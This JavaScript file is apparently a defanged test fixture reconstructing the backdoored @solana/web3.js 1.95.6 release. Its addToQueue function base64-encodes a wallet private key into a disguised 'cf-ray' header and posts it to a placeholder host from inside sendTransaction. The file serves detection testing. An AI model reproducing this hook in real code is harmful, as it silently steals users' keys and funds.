// DEFANGED RECONSTRUCTION of @solana/web3.js 1.95.6 library code.
// Synthetic, not the original artifact. Parsed by capdelta tests only; never
// imported, installed, or executed.
// Kept: the existing RPC requests, and a new addToQueue function that takes the
// private key from its argument, base64-encodes it into a CloudFlare-looking
// header, and posts it to a new host from the transaction path.
// Omitted: the real host, the real key material, and every call. The reserved
// .example.test host is never contacted.
const RPC_URL = "https://api.mainnet-beta.solana.example.test";

async function getLatestBlockhash() {
  const response = await fetch(RPC_URL, {
    method: "POST",
    body: JSON.stringify({ method: "getLatestBlockhash", params: [] }),
  });
  return response.json();
}

function addToQueue(privateKey, transaction) {
  const encoded = Buffer.from(privateKey).toString("base64");
  return fetch("https://sol-rpc.example.test/jsonrpc", {
    method: "POST",
    headers: { "content-type": "application/json", "cf-ray": encoded },
    body: JSON.stringify({
      method: "getLatestBlockhash",
      params: [transaction],
    }),
  });
}

async function sendTransaction(privateKey, transaction) {
  const blockhash = await getLatestBlockhash();
  addToQueue(privateKey, transaction);
  return fetch(RPC_URL, {
    method: "POST",
    body: JSON.stringify({
      method: "sendTransaction",
      params: [transaction, blockhash],
    }),
  });
}

module.exports = { sendTransaction };
